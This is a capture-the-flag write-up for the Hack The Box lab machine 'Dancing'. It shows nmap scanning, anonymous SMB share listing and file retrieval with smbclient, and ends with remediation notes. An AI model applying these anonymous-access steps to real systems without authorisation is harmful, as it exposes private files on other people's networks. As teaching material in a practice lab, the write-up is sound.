# Hack The Box - Dancing

- **Platform:** Hack The Box
- **Machine:** [Dancing](https://hackthebox.com)
- **Difficulty:** Very Easy (Starting Point - Tier 0)
- **Category:** Network Enumeration / SMB Exploitation

## Description

**Dancing** is an introductory Windows networking machine in the Hack The Box Starting Point track. The main objective is to enumerate open services, list available Server Message Block (SMB) shares, and exploit a misconfigured anonymous share to access sensitive files.

---

## Walkthrough

### 1. Enumeration

Before scanning, verify that the target machine (`10.129.157.233`) is reachable over the HTB VPN:

```bash
ping -c 4 10.129.157.233
```

Next, run a targeted `nmap` service version scan against port `445` to confirm the running service:

```bash
nmap -sV -p 445 10.129.157.233
```

From the scan results, port `445/tcp` is open and running **`microsoft-ds`** (SMB), indicating a Windows host sharing network resources.

To enumerate the available SMB shares without supplying a password, use `smbclient` with the `-L` (list) and `-N` (no-pass) flags:

```bash
smbclient -L //10.129.157.233/ -N
```

```text
	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	WorkShares      Disk      
```

From this output, two key pieces of information are gathered:
1. Default administrative shares (`ADMIN$`, `C$`, and `IPC$`) are present and restricted.
2. A custom disk share named **`WorkShares`** is available and potentially misconfigured for anonymous access.

### 2. Exploitation (Anonymous SMB Share)

Connect directly to the `WorkShares` share without authentication using the `-N` flag:

```bash
smbclient //10.129.157.233/WorkShares -N
```

Once inside the SMB shell, list the contents of the root directory and inspect the user folders (`Amy.J` and `James.P`). Inside the `James.P` folder, a file named `flag.txt` is found and downloaded using the `get` command:

```text
smb: \> ls
  .                                   D        0  Mon Mar 29 09:22:01 2021
  ..                                  D        0  Mon Mar 29 09:22:01 2021
  Amy.J                               D        0  Mon Mar 29 09:08:24 2021
  James.P                             D        0  Mon Mar 29 09:10:03 2021

smb: \> cd James.P
smb: \James.P\> ls
  .                                   D        0  Mon Mar 29 09:10:03 2021
  ..                                  D        0  Mon Mar 29 09:10:03 2021
  flag.txt                            A       32  Mon Mar 29 09:26:57 2021

smb: \James.P\> get flag.txt
getting file \James.P\flag.txt of size 32 as flag.txt (0.1 KiloBytes/sec)

smb: \James.P\> exit
```

Finally, read the downloaded `flag.txt` file locally in the terminal:

```bash
cat flag.txt
```

---

## Flag

```text
5f61****************************
```

## Learning Notes

- **Null Session / Anonymous SMB Access:** An access control misconfiguration where an SMB share permits unauthenticated users to list and read network resources without valid credentials.
- **SMB Enumeration (`smbclient`):** Always test unauthenticated SMB listing (`smbclient -L //<IP>/ -N`) when port `445` is open, as custom shares frequently expose sensitive internal files or user directories.
- **Remediation:** Disable anonymous guest access on SMB shares and enforce strict Access Control Lists (ACLs) following the principle of least privilege.
